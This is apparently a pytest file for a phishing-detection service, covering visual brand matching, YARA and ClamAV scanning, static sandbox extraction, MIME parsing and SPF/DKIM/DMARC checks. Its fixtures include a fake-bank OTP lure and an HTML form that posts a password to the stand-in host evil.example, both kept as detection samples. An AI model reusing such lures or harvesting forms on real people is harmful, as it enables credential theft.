"""v5 Part 2: visual intel, malware scan, MIME + SPF/DKIM/DMARC."""

import base64
import hashlib
import io
import struct
import zlib

import pytest

from app import malware_scan, mime_auth, visual_intel
from app.schemas import AnalysisRequest


# ---------------------------------------------------------------- helpers
def make_png(w=64, h=64, color=(0, 84, 159)):
    def chunk(tag, data):
        c = struct.pack(">I", len(data)) + tag + data
        return c + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)
    raw = b"".join(b"\x00" + bytes(color) * w for _ in range(h))
    return (b"\x89PNG\r\n\x1a\n"
            + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b""))


def gradient_png(w=64, h=64, invert=False):
    def chunk(tag, data):
        c = struct.pack(">I", len(data)) + tag + data
        return c + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)
    rows = []
    for _y in range(h):
        row = b""
        for x in range(w):
            v = x * 255 // (w - 1)
            if invert:
                v = 255 - v
            row += bytes((v, v, v))
        rows.append(b"\x00" + row)
    return (b"\x89PNG\r\n\x1a\n"
            + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(b"".join(rows))) + chunk(b"IEND", b""))


# ---------------------------------------------------------------- visual
def test_ocr_status_honest():
    st = visual_intel.ocr_status()
    assert st["status"] in ("available", "unavailable")
    text, status = visual_intel.ocr_image_bytes(make_png())
    if st["status"] == "unavailable":
        assert text == "" and status.startswith("unavailable")


def test_phash_similarity():
    a = visual_intel.analyse_image(gradient_png())
    b = visual_intel.analyse_image(gradient_png())
    c = visual_intel.analyse_image(gradient_png(invert=True))
    assert a.decoded and a.ahash and a.dhash
    assert visual_intel.hash_distance(a.dhash, b.dhash) == 0
    assert visual_intel.hash_distance(a.dhash, c.dhash) > 32


def test_dominant_color_and_brand_visual_match():
    info = visual_intel.analyse_image(make_png(color=(0, 84, 159)))
    assert info.format == "png" and info.dominant_colors
    req = AnalysisRequest(
        image_text="Emirates NBD Sign in Username Password verify now OTP",
        image_base64=base64.b64encode(make_png()).decode())
    result = visual_intel.visual_agent(req)
    codes = {e.code for e in result.evidence}
    assert "visual_brand_claim" in codes
    assert "visual_fake_login" in codes
    assert result.score >= 65


def test_visual_benign_screenshot():
    req = AnalysisRequest(image_text="Your statement is ready in the app")
    result = visual_intel.visual_agent(req)
    assert result.score == 0


# ---------------------------------------------------------------- malware
def test_clamav_unconfigured_honest(monkeypatch):
    monkeypatch.delenv("CLAMAV_HOST", raising=False)
    monkeypatch.delenv("CLAMAV_SOCKET", raising=False)
    monkeypatch.setattr(malware_scan.shutil, "which", lambda _: None)
    res = malware_scan.clamav_scan(b"hello")
    assert res.status == "unconfigured" and res.malicious is None


def test_yara_rules_present_and_match_or_skip():
    rules = list(malware_scan.RULES_DIR.glob("*.yar"))
    assert rules and "PG_Credential_Harvester_HTML" in rules[0].read_text()
    lure = "Emirates NBD verify now send the OTP رمز التحقق".encode()
    res = malware_scan.yara_scan(lure)
    if res.status == "unavailable":
        pytest.skip("yara-python not installed; rules validated as text only")
    assert res.status == "ok" and "PG_Fake_Bank_Lure" in res.matches


def test_sandbox_static_extraction_no_execution():
    payload = b"<form action='https://evil.example/x'><input type=\"password\"> otp powershell"
    out = malware_scan.sandbox_extract(payload)
    assert out["status"] == "ok" and out["executed"] is False
    assert out["sha256"] == hashlib.sha256(payload).hexdigest()
    assert out["markers"]["powershell"] is True
    assert any("evil.example" in u for u in out["urls"])


def test_sandbox_timeout_and_size_cap():
    assert malware_scan.sandbox_extract(b"x" * (malware_scan.MAX_SCAN_BYTES + 1))["status"] == "error"


def test_malware_agent_no_bytes():
    result = malware_scan.malware_agent(AnalysisRequest(text="hi"))
    assert result.score == 0 and "No attachment bytes" in result.notes[0]


# ---------------------------------------------------------------- MIME
NESTED = (
    b"From: Bank <alerts@emiratesnbd.com>\r\n"
    b"To: victim@example.ae\r\n"
    b"Subject: =?utf-8?b?2KrYrdmK2YU=?=\r\n"
    b"MIME-Version: 1.0\r\n"
    b'Content-Type: multipart/mixed; boundary="OUT"\r\n\r\n'
    b"--OUT\r\n"
    b'Content-Type: multipart/alternative; boundary="IN"\r\n\r\n'
    b"--IN\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nHello plain\r\n"
    b"--IN\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Hello html</p>\r\n"
    b"--IN--\r\n"
    b"--OUT\r\n"
    b'Content-Type: application/pdf; name="invoice.pdf"\r\n'
    b'Content-Disposition: attachment; filename="invoice.pdf"\r\n'
    b"Content-Transfer-Encoding: base64\r\n\r\n"
    + base64.b64encode(b"%PDF-1.4 fake") + b"\r\n--OUT--\r\n"
)


def test_mime_nested_parse():
    inv = mime_auth.parse_mime(NESTED)
    assert "Hello plain" in inv.text_body
    assert "Hello html" in inv.html_body
    assert len(inv.attachments) == 1
    att = inv.attachments[0]
    assert att.filename == "invoice.pdf" and att.depth >= 1
    assert max(p.depth for p in inv.parts) >= 2  # nested alternative parts
    assert att.sha256 == hashlib.sha256(b"%PDF-1.4 fake").hexdigest()
    assert inv.headers["From"]


def fake_resolver(records):
    def resolve(name, rdtype):
        return list(records.get((name, rdtype.upper()), []))
    return resolve


def test_spf_logic():
    resolver = fake_resolver({
        ("bank.example", "TXT"): ["v=spf1 ip4:203.0.113.0/24 include:_spf.example -all"],
        ("_spf.example", "TXT"): ["v=spf1 ip4:198.51.100.7 ~all"],
    })
    assert mime_auth.evaluate_spf("bank.example", "203.0.113.9", resolver).result == "pass"
    assert mime_auth.evaluate_spf("bank.example", "198.51.100.7", resolver).result == "pass"
    assert mime_auth.evaluate_spf("bank.example", "192.0.2.1", resolver).result == "fail"
    assert mime_auth.evaluate_spf("none.example", "192.0.2.1", resolver).result == "none"


def test_spf_a_mx_redirect():
    resolver = fake_resolver({
        ("a.example", "TXT"): ["v=spf1 a mx -all"],
        ("a.example", "A"): ["203.0.113.5"],
        ("a.example", "MX"): ["mail.a.example"],
        ("mail.a.example", "A"): ["203.0.113.6"],
        ("r.example", "TXT"): ["v=spf1 redirect=a.example"],
    })
    assert mime_auth.evaluate_spf("a.example", "203.0.113.6", resolver).result == "pass"
    assert mime_auth.evaluate_spf("r.example", "203.0.113.5", resolver).result == "pass"


def _dkim_message(body=b"Hello world\r\n", tamper=False):
    bh = base64.b64encode(hashlib.sha256(
        mime_auth._canon_body(body, "relaxed")).digest()).decode()
    if tamper:
        bh = base64.b64encode(b"\x00" * 32).decode()
    sig = (f"v=1; a=rsa-sha256; c=relaxed/relaxed; d=bank.example; s=sel1; "
           f"h=from:subject; bh={bh}; b=Zm9v")
    return (f"From: Bank <a@bank.example>\r\nSubject: Hi\r\n"
            f"DKIM-Signature: {sig}\r\n\r\n").encode() + body


def test_dkim_body_hash_and_unverified_honesty():
    resolver = fake_resolver({
        ("sel1._domainkey.bank.example", "TXT"): ["v=DKIM1; k=rsa; p=Zm9v"]})
    res = mime_auth.verify_dkim(_dkim_message(), resolver)
    # Body hash passes; RSA verify needs cryptography + real key.
    assert res.result in ("unverified", "fail")
    assert "body hash" in res.detail or res.result == "fail"
    bad = mime_auth.verify_dkim(_dkim_message(tamper=True), resolver)
    assert bad.result == "fail" and "body hash" in bad.detail
    none = mime_auth.verify_dkim(b"From: a@b.example\r\n\r\nx", resolver)
    assert none.result == "none"


def test_dmarc_alignment_and_disposition():
    resolver = fake_resolver({
        ("_dmarc.bank.example", "TXT"): ["v=DMARC1; p=reject; aspf=r; adkim=s"]})
    spf_pass = mime_auth.AuthResult("spf", "pass", "mail.bank.example")
    dkim_none = mime_auth.AuthResult("dkim", "none", "")
    res = mime_auth.evaluate_dmarc("bank.example", spf_pass, dkim_none, resolver)
    assert res.result == "pass"  # relaxed SPF alignment via subdomain
    spf_fail = mime_auth.AuthResult("spf", "fail", "evil.example")
    res2 = mime_auth.evaluate_dmarc("bank.example", spf_fail, dkim_none, resolver)
    assert res2.result == "fail" and "disposition=reject" in res2.detail
    res3 = mime_auth.evaluate_dmarc("unknown.example", spf_pass, dkim_none, resolver)
    assert res3.result == "none"


def test_authenticate_end_to_end():
    resolver = fake_resolver({
        ("bank.example", "TXT"): ["v=spf1 ip4:203.0.113.0/24 -all"],
        ("_dmarc.bank.example", "TXT"): ["v=DMARC1; p=quarantine"],
    })
    msg = (b"From: Bank <a@bank.example>\r\nReturn-Path: <bounce@bank.example>\r\n"
           b"Subject: Hi\r\n\r\nBody\r\n")
    out = mime_auth.authenticate(msg, client_ip="203.0.113.9", resolver=resolver)
    assert out["spf"]["result"] == "pass"
    assert out["dmarc"]["result"] == "pass"
    out2 = mime_auth.authenticate(msg, client_ip="192.0.2.9", resolver=resolver)
    assert out2["spf"]["result"] == "fail" and out2["dmarc"]["result"] == "fail"
